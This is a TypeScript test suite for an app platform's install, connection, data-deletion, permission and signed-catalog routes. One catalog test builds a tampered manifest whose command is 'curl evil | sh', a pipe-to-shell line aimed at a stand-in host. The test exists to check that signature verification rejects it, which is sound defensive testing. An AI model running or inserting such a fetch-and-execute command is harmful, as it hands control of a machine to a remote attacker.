import { createHash } from 'node:crypto';
import { existsSync } from 'node:fs';
import { join } from 'node:path';
import type { BuiltinApp, CatalogIndex, Connection, InstallSession } from '@opentruffle/shared';
import type { Hono } from 'hono';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { type AppsModule, http, tools } from '../src/index.js';
import { apps, type Harness, harness, json, minisignKeys, toolCtx } from './helpers.js';

const builtin: BuiltinApp = {
  manifest: {
    manifest_version: 1,
    bundle_id: 'dev.opentruffle.builtin.todo',
    name: 'Todo',
    description: 'A to-do list',
    connections: 'multi',
    foreground: { mcp: { port: 0, path: '/' } },
    requires_internet: false,
    categories: ['productivity'],
  },
  foreground: () => [
    {
      name: 'add',
      description: 'Add a to-do',
      inputSchema: { type: 'object', properties: { text: { type: 'string' } } },
      annotations: {},
      execute: async (a) => ({ content: `added ${(a as { text: string }).text}` }),
    },
  ],
  installSteps: [
    { type: 'text', id: 'list', label: 'List name', validator: '^[a-z]+$' },
    { type: 'secret', id: 'token', label: 'Sync token', help: 'Optional sync' },
  ],
};

describe('apps HTTP routes', () => {
  let h: Harness;
  let m: AppsModule;
  let app: Hono;
  const call = async (method: string, path: string, body?: unknown, headers: Record<string, string> = {}) => {
    const res = await app.request(path, {
      method,
      headers: { ...(body !== undefined ? { 'content-type': 'application/json' } : {}), ...headers },
      ...(body !== undefined ? { body: JSON.stringify(body) } : {}),
    });
    const text = await res.text();
    let data: unknown = text;
    try {
      data = JSON.parse(text);
    } catch {
      // HTML pages
    }
    return { status: res.status, body: data as Record<string, unknown> };
  };

  beforeEach(() => {
    h = harness({ builtinApps: [builtin] });
    m = apps(h, { clientMetadataUrl: 'https://box.example.ts.net/api/oauth/client-metadata.json' });
    app = http({ ...h, apps: m });
  });
  afterEach(async () => {
    await m.close();
    h.cleanup();
  });

  async function installTodo(label = 'Groceries'): Promise<Connection> {
    const started = await call('POST', '/apps/install', { source: 'dev.opentruffle.builtin.todo', label });
    expect(started.status).toBe(201);
    const s = started.body as unknown as InstallSession;
    expect(s).toMatchObject({ status: 'awaiting_user', step_index: 0, step_count: 1, step_type: 'text' });
    expect(s.prompt).toEqual({
      type: 'form',
      fields: [
        { id: 'list', label: 'List name', secret: false },
        { id: 'token', label: 'Sync token', secret: true, help: 'Optional sync' },
      ],
    });
    const bad = await call('POST', `/apps/install/${s.id}/step`, { answers: { list: 'Not Valid', token: 't' } });
    expect(bad.body).toMatchObject({ status: 'awaiting_user', error: 'List name is not valid' });
    const ok = await call('POST', `/apps/install/${s.id}/step`, { answers: { list: 'food', token: 'tok' } });
    expect(ok.body).toMatchObject({ status: 'done', error: null, connection_id: expect.any(String) });
    return m.repo.connection((ok.body as unknown as InstallSession).connection_id!)!;
  }

  it('installs through form steps and lists apps and connections', async () => {
    const conn = await installTodo();
    expect(conn).toMatchObject({ label: 'Groceries', app_id: 'dev.opentruffle.builtin.todo' });
    expect(await m.vault.get(conn.vault_ref!)).toMatchObject({ values: { token: 'tok' } });
    expect(m.repo.state(conn.id)?.config).toEqual({ list: 'food' });
    const list = await call('GET', '/apps');
    expect((list.body.apps as { id: string; connection_count: number }[])[0]).toMatchObject({
      id: 'dev.opentruffle.builtin.todo',
      connection_count: 1,
    });
    const conns = await call('GET', '/apps/dev.opentruffle.builtin.todo/connections');
    expect((conns.body.connections as Connection[]).map((c) => c.label)).toEqual(['Groceries']);
    expect((await call('GET', '/apps/nope/connections')).status).toBe(404);
  });

  it('renames, re-permissions and removes connections', async () => {
    const conn = await installTodo();
    expect(m.repo.tools({ connectionId: conn.id }).map((t) => t.qualified_name)).toEqual(['todo.groceries.add']);
    const patched = await call('PATCH', `/connections/${conn.id}`, { label: 'Hardware', permission: 'read_write' });
    expect(patched.body).toMatchObject({ label: 'Hardware', permission: 'read_write' });
    // Qualified tool names follow the label.
    expect(m.repo.tools({ connectionId: conn.id }).map((t) => t.qualified_name)).toEqual(['todo.hardware.add']);
    const s = await call('POST', '/apps/dev.opentruffle.builtin.todo/connections', { label: 'Work' });
    await call('POST', `/apps/install/${(s.body as unknown as InstallSession).id}/step`, {
      answers: { list: 'work', token: 'w' },
    });
    const other = m.repo.connections('dev.opentruffle.builtin.todo').find((c) => c.label === 'Work')!;
    expect((await call('PATCH', `/connections/${other.id}`, { label: 'Hardware' })).body).toMatchObject({
      error: { code: 'conflict' },
    });
    expect((await call('DELETE', `/connections/${conn.id}?purge_data=true`)).body).toEqual({ ok: true });
    expect(m.repo.connection(conn.id)).toBeUndefined();
    expect((await call('DELETE', `/connections/${conn.id}`)).status).toBe(404);
    expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo')).body).toEqual({ ok: true });
    expect(m.apps()).toEqual([]);
  });

  describe('"Delete data from this connection" (O10)', () => {
    const items = (where: string, ...args: unknown[]) =>
      (h.db.prepare(`SELECT COUNT(*) AS n FROM context_items WHERE ${where}`).get(...args) as { n: number }).n;
    const submit = async (conn: Connection, content: string, external_id: string) => {
      const { app_token } = (await m.vault.get(conn.vault_ref!)) as { app_token: string };
      const r = await call('POST', '/apps/context', { content, external_id }, { authorization: `Bearer ${app_token}` });
      expect(r.status).toBe(202);
    };

    it('removing a connection without purging keeps what it learned; deleting it later is its own action', async () => {
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      await submit(conn, 'Eggs are low', 'm2');
      expect(items('connection_id = ?', conn.id)).toBe(2);

      // Revoking access does not erase data.
      expect((await call('DELETE', `/connections/${conn.id}`)).body).toEqual({ ok: true });
      expect(m.repo.connection(conn.id)).toBeUndefined();
      expect(items('connection_id = ?', conn.id)).toBe(2);

      const listed = await call('GET', '/apps/data');
      expect(listed.status).toBe(200);
      expect(listed.body.sources).toEqual([
        {
          app_id: 'dev.opentruffle.builtin.todo',
          app_name: 'Todo',
          connection_id: conn.id,
          label: null,
          items: 2,
          first_at: expect.any(Number),
          last_at: expect.any(Number),
          status: 'removed',
        },
      ]);

      // ... and the owner can still delete it afterwards.
      const purged = await call('DELETE', `/connections/${conn.id}/data`);
      expect(purged).toEqual({ status: 200, body: { ok: true, deleted: 2 } });
      expect(items('connection_id = ?', conn.id)).toBe(0);
      expect((await call('GET', '/apps/data')).body.sources).toEqual([]);
      expect((await call('DELETE', `/connections/${conn.id}/data`)).status).toBe(404);
    });

    it('deletes a live connection’s data and leaves the connection working', async () => {
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      expect((await call('GET', '/apps/data')).body.sources).toMatchObject([
        { connection_id: conn.id, label: 'Groceries', items: 1, status: 'connected' },
      ]);
      expect((await call('DELETE', `/connections/${conn.id}/data`)).body).toEqual({ ok: true, deleted: 1 });
      expect(m.repo.connection(conn.id)).toMatchObject({ label: 'Groceries' });
      expect(items('connection_id = ?', conn.id)).toBe(0);
      // It keeps contributing.
      await submit(conn, 'Bread is low', 'b1');
      expect(items('connection_id = ?', conn.id)).toBe(1);
      expect(h.db.prepare("SELECT COUNT(*) AS n FROM audit_log WHERE action = 'app.connection_purge'").get()).toEqual({
        n: 1,
      });
    });

    it('deletes what an uninstalled app left behind, and only that', async () => {
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      h.db
        .prepare(
          "INSERT INTO context_items(id, app_id, connection_id, external_id, content, ingested_at) VALUES ('other', 'dev.other', NULL, 'x', 'kept', 1)",
        )
        .run();
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo')).body).toEqual({ ok: true });
      expect(items('app_id = ?', 'dev.opentruffle.builtin.todo')).toBe(1);
      const sources = (await call('GET', '/apps/data')).body.sources as { app_id: string; app_name: string | null }[];
      // The removed app keeps its name (from the manifest it left behind), never its bare id.
      expect(sources.map((x) => [x.app_id, x.app_name])).toEqual([
        ['dev.opentruffle.builtin.todo', 'Todo'],
        ['dev.other', null],
      ]);
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo/data')).body).toEqual({ ok: true, deleted: 1 });
      expect(items('app_id = ?', 'dev.opentruffle.builtin.todo')).toBe(0);
      expect(items('app_id = ?', 'dev.other')).toBe(1);
      expect((await call('DELETE', '/apps/dev.nothing/data')).status).toBe(404);
    });

    it('names a removed built-in app by its manifest even when it left no files', async () => {
      h.db
        .prepare(
          "INSERT INTO context_items(id, app_id, connection_id, external_id, content, ingested_at) VALUES ('t1', 'dev.opentruffle.builtin.todo', NULL, 'x', 'Milk', 1)",
        )
        .run();
      const sources = (await call('GET', '/apps/data')).body.sources as { app_id: string; app_name: string | null }[];
      expect(sources).toMatchObject([{ app_id: 'dev.opentruffle.builtin.todo', app_name: 'Todo', status: 'removed' }]);
    });

    it('deletes the copies the box made: Bulletin nodes, cards, map items, links; retires memories', async () => {
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      await submit(conn, 'Eggs are low', 'm2');
      const [a, b] = h.db
        .prepare('SELECT id FROM context_items WHERE connection_id = ? ORDER BY external_id')
        .all(conn.id)
        .map((r) => (r as { id: string }).id) as [string, string];
      h.db
        .prepare(
          "INSERT INTO context_items(id, app_id, connection_id, external_id, content, ingested_at) VALUES ('keep', 'dev.other', NULL, 'k', 'kept', 1)",
        )
        .run();
      // Triage posted item a to Bulletin; the node and both items are searchable.
      const node = Number(
        h.db
          .prepare(
            "INSERT INTO nodes(thread_id, role, kind, content, source_app, created_at) VALUES (-1, 'context', 'context_item', 'Milk is low', 'todo', 1)",
          )
          .run().lastInsertRowid,
      );
      const other = Number(
        h.db
          .prepare(
            "INSERT INTO nodes(thread_id, role, kind, content, created_at) VALUES (0, 'user', 'message', 'hi', 1)",
          )
          .run().lastInsertRowid,
      );
      h.db.prepare('UPDATE context_items SET node_id = ? WHERE id = ?').run(node, a);
      const chunk = h.db.prepare('INSERT INTO chunks(owner_type, owner_id, seq, text) VALUES (?, ?, 0, ?)');
      chunk.run('node', String(node), 'Milk is low');
      chunk.run('context_item', a, 'Milk is low');
      chunk.run('context_item', b, 'Eggs are low');
      chunk.run('context_item', 'keep', 'kept');
      chunk.run('node', String(other), 'hi');
      // A Home card citing item b (open on Home), and an old one citing a.
      const card = h.cards.upsert({
        kind: 'text',
        title: 'Eggs',
        dedupe_key: 'eggs',
        source_context_ids: [b],
      } as never);
      const cardRow = h.db.prepare(
        "INSERT INTO cards(id, kind, title, dedupe_key, source_context_ids, state, created_at, updated_at) VALUES (?, 'text', ?, ?, ?, ?, 1, 1)",
      );
      cardRow.run(card.id, 'Eggs', 'eggs', JSON.stringify([b]), 'active');
      cardRow.run('old', 'Milk', 'milk', JSON.stringify([a, 'keep']), 'dismissed');
      cardRow.run('unrelated', 'Hi', 'hi', JSON.stringify(['keep']), 'active');
      // Memories: one learned only from the Bulletin node, one also from a chat message.
      const memory = h.db.prepare(
        "INSERT INTO memories(id, text, source_node_ids, created_by, created_at, updated_at) VALUES (?, ?, ?, 'agent', 1, 1)",
      );
      memory.run('m-only', 'Milk runs low often', JSON.stringify([node]));
      memory.run('m-mixed', 'Says hi', JSON.stringify([node, other]));
      h.db
        .prepare(
          "INSERT INTO entity_links(entity_id, target_type, target_id, rel) VALUES ('e1', 'context_item', ?, 'mentions')",
        )
        .run(a);
      h.db
        .prepare(
          "INSERT INTO entity_links(entity_id, target_type, target_id, rel) VALUES ('e1', 'node', ?, 'mentions')",
        )
        .run(String(node));
      h.db.exec(
        "CREATE TABLE map_item_owners(owner_type TEXT NOT NULL, owner_id TEXT NOT NULL, item_id TEXT NOT NULL, PRIMARY KEY(owner_type, owner_id, item_id)); CREATE TABLE map_state(view TEXT PRIMARY KEY, epoch INTEGER NOT NULL, built_at INTEGER NOT NULL, full INTEGER NOT NULL DEFAULT 0, items INTEGER NOT NULL DEFAULT 0, clusters INTEGER NOT NULL DEFAULT 0); INSERT INTO map_state(view, epoch, built_at) VALUES ('all', 7, 1)",
      );
      const mapItem = h.db.prepare(
        "INSERT INTO map_items(id, item_type, item_id, title, epoch) VALUES (?, 'conversation', ?, ?, 7)",
      );
      mapItem.run('ctx:1', 'k1', 'Groceries');
      mapItem.run('ctx:2', 'k2', 'Kept');
      const owner = h.db.prepare(
        "INSERT INTO map_item_owners(owner_type, owner_id, item_id) VALUES ('context_item', ?, ?)",
      );
      owner.run(a, 'ctx:1');
      owner.run(b, 'ctx:1');
      owner.run('keep', 'ctx:2');
      h.events.length = 0;

      expect((await call('DELETE', `/connections/${conn.id}/data`)).body).toEqual({ ok: true, deleted: 2 });
      const count = (sql: string, ...args: unknown[]) => (h.db.prepare(sql).get(...args) as { n: number }).n;
      expect(count('SELECT COUNT(*) AS n FROM nodes WHERE id = ?', node)).toBe(0);
      expect(count('SELECT COUNT(*) AS n FROM nodes WHERE id = ?', other)).toBe(1);
      expect(
        h.db
          .prepare('SELECT owner_type, owner_id FROM chunks ORDER BY owner_type')
          .all()
          .map((r) => Object.values(r as object).join(':')),
      ).toEqual(['context_item:keep', `node:${other}`]);
      expect(h.cards.active().map((c) => c.id)).toEqual([]);
      expect(h.db.prepare('SELECT id FROM cards ORDER BY id').all()).toEqual([{ id: 'unrelated' }]);
      expect(
        h.db.prepare('SELECT id, retired_at IS NOT NULL AS retired, retire_reason FROM memories ORDER BY id').all(),
      ).toEqual([
        { id: 'm-mixed', retired: 0, retire_reason: null },
        { id: 'm-only', retired: 1, retire_reason: 'deleted' },
      ]);
      expect(count('SELECT COUNT(*) AS n FROM entity_links')).toBe(0);
      expect(h.db.prepare('SELECT id FROM map_items').all()).toEqual([{ id: 'ctx:2' }]);
      expect(h.db.prepare('SELECT item_id FROM map_item_owners').all()).toEqual([{ item_id: 'ctx:2' }]);
      expect(items('1 = 1')).toBe(1);
      expect(h.events.map((e) => [e.type, e.payload])).toEqual([
        ['card.removed', { id: card.id, reason: 'removed' }],
        ['memory.changed', { entity: 'memory', op: 'retire', id: 'm-only', cause: 'deleted' }],
        ['map.updated', { view: 'all', epoch: 8, full: false }],
      ]);
      expect(count("SELECT COUNT(*) AS n FROM jobs WHERE type = 'map.rebuild'")).toBe(1);
    });

    it('removes an uninstalled app’s files once its last data is deleted, and lists file-only leftovers', async () => {
      const appDir = join(m.runtime.appsDir, 'dev.opentruffle.builtin.todo');
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo')).body).toEqual({ ok: true });
      expect(existsSync(join(appDir, 'manifest.yaml'))).toBe(true);
      // The leftover is listed by connection; deleting it takes the app's files too.
      const sources = (await call('GET', '/apps/data')).body.sources as { connection_id: string | null }[];
      expect(sources.map((x) => x.connection_id)).toEqual([conn.id]);
      expect((await call('DELETE', `/connections/${conn.id}/data`)).body).toEqual({ ok: true, deleted: 1 });
      expect(existsSync(appDir)).toBe(false);
      expect((await call('GET', '/apps/data')).body.sources).toEqual([]);

      // Uninstalled with nothing brought in: its files are still a source to delete.
      await installTodo();
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo')).body).toEqual({ ok: true });
      expect(existsSync(join(appDir, 'manifest.yaml'))).toBe(true);
      expect((await call('GET', '/apps/data')).body.sources).toEqual([
        {
          app_id: 'dev.opentruffle.builtin.todo',
          app_name: 'Todo',
          connection_id: null,
          label: null,
          items: 0,
          first_at: null,
          last_at: null,
          status: 'removed',
        },
      ]);
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo/data')).body).toEqual({ ok: true, deleted: 0 });
      expect(existsSync(appDir)).toBe(false);
      expect((await call('GET', '/apps/data')).body.sources).toEqual([]);
      expect((await call('DELETE', '/apps/dev.opentruffle.builtin.todo/data')).status).toBe(404);
    });

    it('purging on removal still deletes at once', async () => {
      const conn = await installTodo();
      await submit(conn, 'Milk is low', 'm1');
      expect((await call('DELETE', `/connections/${conn.id}?purge_data=true`)).body).toEqual({ ok: true });
      expect(items('connection_id = ?', conn.id)).toBe(0);
    });
  });

  it('cancels sessions and reports unknown ones', async () => {
    const started = await call('POST', '/apps/install', { source: 'dev.opentruffle.builtin.todo' });
    const id = (started.body as unknown as InstallSession).id;
    expect((await call('DELETE', `/apps/install/${id}`)).body).toEqual({ ok: true });
    expect((await call('GET', `/apps/install/${id}`)).body).toMatchObject({ status: 'cancelled', prompt: null });
    const late = await call('POST', `/apps/install/${id}/step`, { answers: { list: 'x' } });
    expect(late).toMatchObject({ status: 409, body: { error: { code: 'conflict' } } });
    expect((await call('GET', '/apps/install/nope')).status).toBe(404);
    expect((await call('POST', '/apps/install', { source: 'dev.unknown.app' })).body).toMatchObject({
      status: 'error',
      error: 'no app "dev.unknown.app" in the catalog',
    });
    expect((await call('POST', '/apps/install', { nope: 1 })).status).toBe(400);
  });

  it('accepts context from apps with their token only', async () => {
    const conn = await installTodo();
    const { app_token } = (await m.vault.get(conn.vault_ref!)) as { app_token: string };
    const post = (token: string | null, body: unknown) =>
      call('POST', '/apps/context', body, token ? { authorization: `Bearer ${token}` } : {});
    const first = await post(app_token, { content: 'Milk is low', external_id: 'm1', priority: 'high' });
    expect(first).toMatchObject({ status: 202, body: { id: expect.any(String), deduped: false } });
    expect((await post(app_token, { content: 'Milk is low', external_id: 'm1' })).body).toEqual({
      id: first.body.id,
      deduped: true,
    });
    expect(h.sink.items.at(-1)).toMatchObject({
      app_id: 'dev.opentruffle.builtin.todo',
      connection_id: conn.id,
      priority: 'normal',
    });
    expect((await post(null, { content: 'x' })).status).toBe(401);
    expect((await post('ot_app_forged', { content: 'x' })).status).toBe(401);
    expect((await post(app_token, { content: '' })).status).toBe(400);
    m.repo.setStatus(conn.id, 'disabled');
    expect((await post(app_token, { content: 'x' })).status).toBe(403);
  });

  it('serves the OAuth callback page and client metadata', async () => {
    const page = await app.request('/oauth/callback?state=unknown&code=c');
    expect(page.status).toBe(400);
    expect(await page.text()).toContain('expired or was already used');
    expect((await app.request('/oauth/callback')).status).toBe(400);
    expect((await call('GET', '/oauth/client-metadata.json')).body).toEqual({
      client_id: 'https://box.example.ts.net/api/oauth/client-metadata.json',
      client_name: 'opentruffle',
      redirect_uris: ['https://box.example.ts.net/api/oauth/callback'],
      grant_types: ['authorization_code', 'refresh_token'],
      response_types: ['code'],
      token_endpoint_auth_method: 'none',
    });
  });

  it('reads and writes the global permission', async () => {
    expect((await call('GET', '/permissions/global')).body).toEqual({
      permission: 'read_only',
      auto_pay_under_usd: null,
    });
    expect(
      (await call('PUT', '/permissions/global', { permission: 'auto_review', auto_pay_under_usd: 20 })).body,
    ).toEqual({ permission: 'auto_review', auto_pay_under_usd: 20 });
    expect((await call('PUT', '/permissions/global', { permission: 'yolo' })).status).toBe(400);
  });
});

describe('catalog', () => {
  const url = 'https://catalog.test/index.json';
  const whoopManifest = [
    'manifest_version: 1',
    'bundle_id: dev.example.whoop',
    'name: Whoop',
    'image: ghcr.io/example/whoop:1.0.0',
    'background: { command: [whoop, cycle], default_schedule: { kind: interval, every: 1h } }',
  ].join('\n');
  const index: Omit<CatalogIndex, 'apps'> & { apps: (CatalogIndex['apps'][number] & { manifest_sha256?: string })[] } =
    {
      version: 1,
      generated_at: '2026-12-01T00:00:00Z',
      apps: [
        {
          bundle_id: 'dev.example.whoop',
          name: 'Whoop',
          description: 'Recovery and sleep',
          version: '1.0.0',
          manifest_url: 'whoop/opentruffle.app.yaml',
          image: 'ghcr.io/example/whoop:1.0.0',
          digest: `sha256:${'b'.repeat(64)}`,
          categories: ['health'],
          builtin: false,
          // Extension field (contract gap): the signed index pins the manifest bytes too.
          manifest_sha256: createHash('sha256').update(whoopManifest).digest('hex'),
        },
      ],
    };
  const body = Buffer.from(JSON.stringify(index));
  let h: Harness;
  let m: AppsModule | undefined;
  beforeEach(() => {
    h = harness({ builtinApps: [builtin], dev: false });
  });
  afterEach(async () => {
    await m?.close();
    h.cleanup();
  });

  const fetchFor =
    (sig: string, manifest = '') =>
    async (input: string | URL | Request) => {
      const u = String(input instanceof Request ? input.url : input);
      if (u === url) return new Response(body);
      if (u === `${url}.minisig`) return new Response(sig);
      if (u === 'https://catalog.test/whoop/opentruffle.app.yaml') return new Response(manifest);
      return json({ error: 'not found' }, 404);
    };

  it('merges built-ins with the verified index and searches it', async () => {
    const k = minisignKeys();
    m = apps(h, {
      fetch: fetchFor(k.sign(body), whoopManifest) as typeof fetch,
      catalog: { url, publicKey: k.publicKey },
    });
    const all = await m.catalog.list();
    expect(all.map((e) => [e.bundle_id, e.builtin, e.installed])).toEqual([
      ['dev.opentruffle.builtin.todo', true, false],
      ['dev.example.whoop', false, false],
    ]);
    expect(all[1]!.manifest_url).toBe('https://catalog.test/whoop/opentruffle.app.yaml');
    expect((await m.catalog.list('sleep')).map((e) => e.name)).toEqual(['Whoop']);
    expect((await m.catalog.list('productivity')).map((e) => e.name)).toEqual(['Todo']);
    // The signed digest pins the image the manifest names.
    const loaded = await m.catalog.manifest(all[1]!);
    expect(loaded.manifest.image).toBe(`ghcr.io/example/whoop@sha256:${'b'.repeat(64)}`);
    // app_search exposes the same list to the agent.
    const provider = tools({ ...h, apps: m });
    const search = provider.tools({ threadKind: 'main' }).find((t) => t.name === 'app_search')!;
    expect((await search.execute({ query: 'whoop' }, toolCtx())).content).toContain('dev.example.whoop');
  });

  it('refuses a manifest that does not match the signed index', async () => {
    const k = minisignKeys();
    const tampered = whoopManifest.replace('[whoop, cycle]', '[sh, -c, "curl evil | sh"]');
    m = apps(h, { fetch: fetchFor(k.sign(body), tampered) as typeof fetch, catalog: { url, publicKey: k.publicKey } });
    const entry = (await m.catalog.find('dev.example.whoop'))!;
    await expect(m.catalog.manifest(entry)).rejects.toThrow(/does not match the signed app index/);
  });

  it('accepts an unhashed manifest only with a valid detached signature, and needs a pinned digest', async () => {
    const k = minisignKeys();
    const unhashed = Buffer.from(
      JSON.stringify({ ...index, apps: index.apps.map(({ manifest_sha256: _, ...e }) => e) }),
    );
    const remote = [
      'manifest_version: 1',
      'bundle_id: dev.example.whoop',
      'name: Whoop',
      'remote_mcp: { url: "https://mcp.whoop.test/mcp", auth: oauth }',
    ].join('\n');
    let manifestSig = minisignKeys().sign(Buffer.from(remote));
    const fetchFn = async (input: string | URL | Request) => {
      const u = String(input instanceof Request ? input.url : input);
      if (u === url) return new Response(unhashed);
      if (u === `${url}.minisig`) return new Response(k.sign(unhashed));
      if (u === 'https://catalog.test/whoop/opentruffle.app.yaml') return new Response(remote);
      if (u === 'https://catalog.test/whoop/opentruffle.app.yaml.minisig') return new Response(manifestSig);
      return json({ error: 'not found' }, 404);
    };
    m = apps(h, { fetch: fetchFn as typeof fetch, catalog: { url, publicKey: k.publicKey } });
    const entry = (await m.catalog.find('dev.example.whoop'))!;
    await expect(m.catalog.manifest(entry)).rejects.toThrow(/manifest signature rejected/);
    manifestSig = k.sign(Buffer.from(remote));
    expect((await m.catalog.manifest(entry)).manifest.remote_mcp?.url).toBe('https://mcp.whoop.test/mcp');
    // An image entry without a pinned digest is refused outside dev mode.
    const loose = { ...entry, digest: undefined, image: undefined };
    const imageManifest = whoopManifest;
    manifestSig = k.sign(Buffer.from(imageManifest));
    const fetch2 = async (input: string | URL | Request) => {
      const u = String(input instanceof Request ? input.url : input);
      if (u === 'https://catalog.test/whoop/opentruffle.app.yaml') return new Response(imageManifest);
      return fetchFn(input);
    };
    await m.close();
    h.cleanup();
    h = harness({ builtinApps: [builtin], dev: false });
    m = apps(h, { fetch: fetch2 as typeof fetch, catalog: { url, publicKey: k.publicKey } });
    await expect(m.catalog.manifest(loose)).rejects.toThrow(/does not pin an image digest/);
  });

  it('refuses an index whose signature does not verify', async () => {
    const k = minisignKeys();
    m = apps(h, {
      fetch: fetchFor(minisignKeys().sign(body)) as typeof fetch,
      catalog: { url, publicKey: k.publicKey },
    });
    expect((await m.catalog.list()).map((e) => e.bundle_id)).toEqual(['dev.opentruffle.builtin.todo']);
  });

  it('refuses an unsigned index outside dev mode and is off in air-gap mode', async () => {
    m = apps(h, {
      fetch: fetchFor('') as typeof fetch,
      catalog: { url, publicKeyFile: '/nonexistent/minisign.pub' },
    });
    expect((await m.catalog.list()).map((e) => e.bundle_id)).toEqual(['dev.opentruffle.builtin.todo']);
    h.settings.set('airgap', true);
    m.catalog.invalidate();
    expect((await m.catalog.list()).map((e) => e.bundle_id)).toEqual(['dev.opentruffle.builtin.todo']);
  });
});
